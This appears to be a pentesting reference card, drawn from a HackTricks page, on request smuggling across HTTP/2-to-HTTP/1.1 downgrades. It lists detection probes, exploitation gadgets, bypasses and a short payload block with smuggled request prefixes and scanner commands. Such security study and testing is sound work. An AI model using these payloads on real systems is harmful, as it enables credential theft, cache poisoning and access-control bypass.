`pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades.md)

> When an HTTP/2 edge proxy rewrites requests to HTTP/1.1 for the origin, parser disagreement at the downgrade boundary re-enables request smuggling (H2.TE/H2.CL/H2.0) plus HTTP/2-only CRLF, header-name and pseudo-header injection gadgets.

## Fire when you see (fingerprints)
- Edge speaks HTTP/2 (ALPN h2; 'Using HTTP2' in curl -v --http2) but origin infra is HTTP/1.1 (CDN/WAF/load-balancer fronting)
- Hidden HTTP/2 support despite no ALPN advertisement (reachable via Burp ALPN override)
- HTTP/1.1-style parse error (e.g. '400 Bad chunk') returned when a malformed CL/TE request is sent over HTTP/2
- Front-end adds its own Content-Length on downgrade
- Known vulnerable stacks: Apache mod_proxy (CVE-2023-25690), HAProxy 2.6/2.7 (CVE-2023-25950), Go MaxBytesHandler (CVE-2022-41721)


## Detection
- Confirm H2 at edge: openssl s_client -alpn h2 -connect host:443, or curl -v --http2 https://target
- Probe hidden H2: Burp Repeater 'Allow HTTP/2 ALPN override' + set Protocol HTTP/2 in Inspector (curl --http2-prior-knowledge is NOT an ALPN bypass over HTTPS)
- Send malformed CL/TE over HTTP/2; an HTTP/1.1 back-end parse error signals downgrade conversion
- H2.0 probe: POST to a body-ignoring endpoint (static file / early redirect) with DATA starting a complete HTTP/1.1 request to a unique path, then send clean follow-up and compare to baseline
- Distinguish real smuggling from client-side pipelining before claiming cross-user impact


## Exploitation
- H2.TE: send HTTP/2 POST with transfer-encoding: chunked passed through on downgrade; terminate body early with 0\r\n\r\n then append smuggled HTTP/1.1 request prefix
- H2.CL: front-end forwards a too-small Content-Length; back-end treats remaining DATA as next request
- H2.0: valid POST whose body the HTTP/1.1 back-end ignores becomes a second request (no forbidden field/false length needed)
- CRLF/LF injection in HTTP/2 header VALUE (foo: bar\r\ntransfer-encoding: chunked) synthesizes a back-end-only header on downgrade
- Header-NAME injection (spaces/colons in name) re-introduces transfer-encoding after a value-only hotfix
- Pseudo-header / request-line injection via unvalidated :method/:path/:authority/:scheme to inject a secondary request line or change routing/cache/SSRF target
- Request tunnelling when upstream connection not reused: nest complete GET /probe after the split point; a second HTTP/1.1 status line inside one H2 response body confirms; HEAD-with-nonzero-CL trick leaks tunneled response


## Escalation
- Cross-user queue poisoning (credential/cookie capture, response queue desync)
- Cache poisoning via smuggled request
- Front-end control / auth bypass by smuggling internal-path or header-override requests (X-Forwarded-* injection)
- Internal-header leak and SSRF via pseudo-header prefix manipulation
- Reuse-locked cases pivot to HTTP Connection Request Smuggling


## Bypasses
- Manufacture dangerous HTTP/1.1 bytes during downgrade instead of sending literal TE header (defeats edges that strip transfer-encoding)
- Header-name injection to bypass value-only newline fixes
- Pseudo-header injection when literal TE is blocked but pseudo-headers aren't normalized
- ALPN override to reach hidden H2 endpoints


## Payloads
```
:method: POST / :path: /login / transfer-encoding: chunked  then DATA  0\r\n\r\nGET /probe HTTP/1.1\r\nHost: example.com\r\nX: x
foo: bar\r\ntransfer-encoding: chunked  (CRLF value injection) then  0\r\n\r\nGET /admin HTTP/1.1...
http2smugl detect https://target
smugglefuzz scan -u https://target --confirm
python3 h2csmuggler.py -u https://target -x 'GET /admin HTTP/1.1\r\nHost: target\r\n\r\n'
```


## Tools
- Burp Request Smuggler v3.0+ (parser-discrepancy detection, H2 tunnelling/header-injection probes, enable HTTP/2 probing + ALPN override)
- http2smugl (H2->H1 detector/raw requester; request subcommand accepts \r \n \x3a)
- SmuggleFuzz (downgrade scanner, customizable gadgets, --confirm)
- h2cSmuggler (Bishop Fox, clear-text h2c upgrade tunnelling)
- openssl s_client / curl (ALPN checks only - cannot replay raw H2 frames)


## Notes
- HTTP/2 end-to-end is immune; the H2->H1 downgrade boundary is the attack surface
- RFC 9113: connection-specific headers (transfer-encoding/upgrade/keep-alive/proxy-connection) make an H2 message malformed; te only valid as 'te: trailers'; CL must equal sum of DATA frame lengths
- A changed follow-up response is a signal, not proof of cross-user impact
- h2c upgrade smuggling (Upgrade: h2c forwarded to back-end) is related but distinct from CL/TE downgrade


## Related
- h2c-smuggling.md / Upgrade Header Smuggling
- http-connection-request-smuggling.md
- http2-protocol-dos.md
- request tunnelling (advanced request smuggling)
- CL.0 request smuggling

---

